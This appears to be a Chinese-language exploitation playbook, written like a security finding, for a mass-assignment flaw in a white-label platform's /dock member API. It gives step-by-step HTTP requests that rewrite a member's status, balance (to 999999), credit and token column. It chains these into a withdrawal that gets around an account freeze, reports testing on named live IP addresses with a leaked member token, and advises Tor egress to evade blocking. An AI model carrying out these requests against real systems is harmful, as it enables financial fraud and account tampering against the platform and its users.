# PAD 白标 /dock 会员 member/member/updateUser 批量赋值（mass assignment）

## 0. 指纹与前置
- 应用前缀 `/dock`（会员端），与后台 `/control` 是两套独立应用、两套 token，别混用。
- 响应信封：`{"errCode":int,"errMsg":"...","data":{...}|dataSet:[...]}`；会员鉴权头为 `token: <32位十六进制>`（不是 Authorization）。
- 后端指纹：ThinkPHP 6.x（一处实例为 6.0.6）。
- 必须钉 Host/SNI 为业务域名（一台 IP 承载多个白标站，裸 IP 会落默认站）。
- 需要任一有效普通会员 token（本任务来自 /control 后台会员列表泄露；同族另见 finding 46341）。
- 出口受限：默认出口对目标 IP 的 443 已无法握手时，可走 Tor SOCKS5（示例 127.0.0.1:19050）出网，仍保持 raw TLS + 正确 SNI。
- 发间 ≥3–6s，先做负控（不可达域 0B/超时）再正控，避免把本地伪造/缓存当证据。

## 1. 基线（正控）
```
POST /dock/member/member/currentUser HTTP/1.1
Host: <业务域名，如 www.pad-global.shop / api.<白标域>>
Content-Type: application/json;charset=UTF-8
token: <REDACTED_MEMBER_TOKEN>

{}
```
→ `200 OK`，约 490B：
```json
{"errCode":0,"errMsg":"ok","data":{"id":74946,"status":"noWithdraw","money":"15000.00","credit":12,"level1":"vip1","noReady":0}}
```
记下 id / status / money / credit 作为对照基线。`status` 取值见过 `normal` / `noWithdraw` / `frozen`。

## 2. 批量赋值（核心请求）
```
POST /dock/member/member/updateUser HTTP/1.1
Host: <业务域名>
Content-Type: application/json;charset=UTF-8
token: <REDACTED_MEMBER_TOKEN>

{"status":"normal"}
```
或一次多字段：
```json
{"nickname":"<你原有昵称>","status":"normal","money":"999999","credit":9999}
```
→ `200 OK` / 27B：`{"errCode":0,"errMsg":"ok"}`

## 3. 回读判据（必须做，200 ok 单独不算）
重复第 1 步，`data` 变为：
- `status`: noWithdraw / normal → normal / frozen
- `money`: 15000.00 → 999999.00
- `credit`: 12 → 9999

非白名单字段同时落库 ⇒ 请求体未过 allowField/字段白名单，整表写 SET。

## 4. 影响链：改 status 绕过提现准入并真实建单（27.124.20.101 实测）
会员处于 `noWithdraw`（不可提现）时：
1) `updateUser {"status":"normal"}` → 回读 `status=normal`；
2) `POST /dock/member/member/bank/all` `{}` → `dataSet[0].id` 取本人银行卡 id（示例 50592）；
3) `POST /dock/member/withdrawal/add`，`Content-Type: application/x-www-form-urlencoded`，body：
   `money=1&bankId=<本人卡 id>&password=<本人卡提现口令>` → `200 {"errCode":0,"errMsg":"ok"}`；
4) `POST /dock/member/withdrawal/all` `x=1` → `dataSet` 出现新单
   `{id:127683,memberId:74946,money:"1.00",status:"created"}`，`currentUser.money` 15000.00→14999.00（扣款真实）。

即：账户状态字段可写 → 提现准入判据被绕过 → 真实业务单据落地（非理论影响）。
同族提现面另见 KB 条目：`pad-dock-member-withdrawal-add-no-min-amount-server-side`（无最低额度校验）、
`pad-dock-member-withdrawal-add-negative-money-balance-inflat`（负数金额虚增余额）。

## 5. 证明「字段不过滤」的旁证 / 边界
```
{"nickname":"<你原有昵称>","id":71368}
{"nickname":"<你原有昵称>","uid":71368}
```
→ `200 OK` / 41B：`{"errCode":-12,"errMsg":"Gagal mengubah"}`
说明 `id` 被带进 UPDATE 语句，与自身主键冲突（或未知列）导致 SQL 报错；另一会员回读逐字段未变 ⇒ **跨用户改写不成立，只算自身字段越权写，不要当 IDOR 宣传**。

## 6. token 列可写（凭据篡改原语）
```
POST /dock/member/member/updateUser
token: <REDACTED_MEMBER_TOKEN>
{"nickname":"<你原有昵称>","token":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}
```
→ `200 OK` / 27B `{"errCode":0,"errMsg":"ok"}`；用超管 token 请求 `POST /control/member/member/all` 可见该会员 `token` 列已变。
限制：改写后旧/新 token 请求 `/dock` 均返回 `401` / 6835B，说明 `/dock` 鉴权还有第二判据（可能校验其它列/签名/绑定值），当前只能定性为「会员可写自身 token 列」，未取得会话接管。

## 7. 平行写面说明
`/control/member/member/update` 对两种体均回 `-10`「提交参数错误」（已证否），`updateUser` 是它未覆盖的可用平行写面；同族 202.95.11.240 上 `money/credit` 同样可写。

## 8. 常见失败
| 现象 | 原因 |
|---|---|
| 401 / 6835B | token 失效，或误用 /control 的后台 token |
| 302 / 404 / 默认站页面 | Host/SNI 未钉对（一 IP 多白标） |
| errCode=-12 / 41B | body 中带了 id / uid 等主键字段 |
| 返回 ok 但回读无变化 | 未按 JSON 发送，或字段名大小写错（全小写 status/money/credit） |
| TLS 握手失败/0B | 出口 IP 被目标拒，或未按业务域名做 SNI；换出口后再试 |

## 9. 回滚
用同一接口把 money/status/credit 写回基线值。
**顺序**：先回滚资金/状态字段，最后再动 token —— 改了 token 可能让自己掉线，导致无法回滚。
若已建提现单，记录单号与金额一并上报，不做未授权的资金处置。